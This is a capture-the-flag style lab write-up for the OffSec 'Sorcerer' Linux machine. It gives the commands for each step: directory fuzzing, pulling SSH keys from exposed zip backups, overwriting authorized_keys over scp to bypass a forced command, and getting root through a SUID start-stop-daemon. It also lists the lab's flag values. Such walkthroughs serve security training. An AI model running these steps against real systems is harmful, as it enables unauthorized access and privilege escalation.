# Lab Report - Sorcerer


# Overview 
---
- **Difficulty**: Intermediate
- **Community Rating**: Intermediate
- **Platform**: Linux
- **Link**: https://portal.offsec.com/machine/sorcerer-472/overview/details

## Resolution Summary 
---
Exposed zip backup files on a web application on port 7742 allowed for SSH keys recovery for the `max` user. Next, a foothold was obtained by overwritting the `authorized_keys` file under `max`'s SSH directory to remove the forced script execution upon connection, which prevented us from gaining a shell at first. Finally, we abused the `start-stop-daemon` binary, which had its SUID bit set, leading to a root shell.  

# Information Gathering 
---
- To begin with, we performed an Nmap scan in order to discover available services on the target. We noticed that several web applications were available (on port 80, 7742 and 8080): 
```bash
sudo nmap 192.168.169.100 -p- -vv -sCV
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- While most of them did reveal anything in particular, the web application on port 7742 exposed a `/zipfile` directory: 
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt:FUZZ -u http://192.168.169.100:7742/FUZZ -t 180 -ic
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- Under there, we found 4 zip files, which we downloaded to our machine: 
```bash
http://192.168.169.100:7742/zipfiles/
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- After extracting the content from the zip files, we noticed that `max.zip` held SSH keys, as well as a custom script: 
```bash
unzip max.zip
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


# Exploitation
---
- When attempting to connect over SSH, we encountered an error that specifies the usage of `scp`:
```bash
ssh max@192.168.169.100 -i .ssh/id_rsa
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- The source of the error was further confirmed by inspecting the `authorized_keys` file, as well as the custom script `scp_wrapper.sh`. 
- Upon connecting over SSH as `max` using his private key, we triggered the `scp` wrapper, which forced us to use `scp` instead of gaining a shell over SSH: 
```bash
cat scp_wrapper.sh
cat .ssh/authorized_keys
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Knowing that, we attempted to upload a file to the server using `scp`, which proved that we could upload data to the server: 
```bash
scp -O -i .ssh/id_rsa test.txt max@192.168.169.100:/home/max/test.txt
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- Side Note: Without the `-O` option, you would receive the following error: 
```bash
scp: Received message too long 1094927173
```
- Using the option above helps avoid this issue by splitting the request
<p align="center">
  <img src="./assets/Screenshots/side1.png" />
</p>


- Next, we attempted to overwrite the `authorized_keys` file with another version (without the `command` field): 
```bash
echo 'no-port-forwarding,no-X11-forwarding,no-agent-forwarding,no-pty ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQC39t1AvYVZKohnLz6x92nX2cuwMyuKs0qUMW9Pa+zpZk2hb/ZsULBKQgFuITVtahJispqfRY+kqF8RK6Tr0vDcCP4jbCjadJ3mfY+G5rsLbGfek3vb9drJkJ0+lBm8/OEhThwWFjkdas2oBJF8xSg4dxS6jC8wsn7lB+L3xSS7A84RnhXXQGGhjGNfG6epPB83yTV5awDQZfupYCAR/f5jrxzI26jM44KsNqb01pyJlFl+KgOs1pCvXviZi0RgCfKeYq56Qo6Z0z29QvCuQ16wr0x42ICTUuR+Tkv8jexROrLzc+AEk+cBbb/WE/bVbSKsrK3xB9Bl9V9uRJT/faMENIypZceiiEBGwAcT5lW551wqctwi2HwIuv12yyLswYv7uSvRQ1KU/j0K4weZOqDOg1U4+klGi1is3HsFKrUZsQUu3Lg5tHkXWthgtlROda2Q33jX3WsV8P3Z4+idriTMvJnt2NwCDEoxpi/HX/2p0G5Pdga1+gXeXFc88+DZyGVg4yW1cdSR/+jTKmnluC8BGk+hokfGbX3fq9BIeiFebGnIy+py1e4k8qtWTLuGjbhIkPS3PJrhgSzw2o6IXombpeWCMnAXPgZ/x/49OKpkHogQUAoSNwgfdhgmzLz06MVgT+ap0To7VsTvBJYdQiv9kmVXtQQoUCAX0b84fazWQQ== max@sorcerer' > authorized_keys
scp -O -i .ssh/id_rsa authorized_keys max@192.168.169.100:/home/max/.ssh/authorized_keys
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- Afterwards, we were able to log in via SSH: 
```bash
ssh max@192.168.169.100 -i .ssh/id_rsa
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Before going any further, we upgraded our current shell: 
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
#Press CTRL + Z to background the shell
stty raw -echo; fg
```

# Privilege Escalation
---
- When inspecting binaries with SUID bit set, we noticed that `start-stop-daemon` was one of them:
```bash
find / -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- We abused it and gained a root shell: 
```bash
/usr/sbin/start-stop-daemon -S -x /bin/sh -- -p
id
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- Finally, we collected the flags: 
```bash
cat /home/dennis/local.txt && cat /root/proof.txt && id && ip a
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


# Trophy 
---
**local.txt → `b739ae26354f2e4aa81cd44bf80beccd`  

**proof.txt → `f98772033a9a4beded31e087e7a11270`**

# Lessons Learned
---
- Upon logging in using SSH private key, scripts may be automatically run.
	- Such script are specified in the `command` field inside the `authorized_keys` file.

- When encountering the following error when using `sccp`: 
```bash
scp: Received message too long 1094927173
```
- We can use the `-O` option to remediate this (it will split the request into multiple sends). 
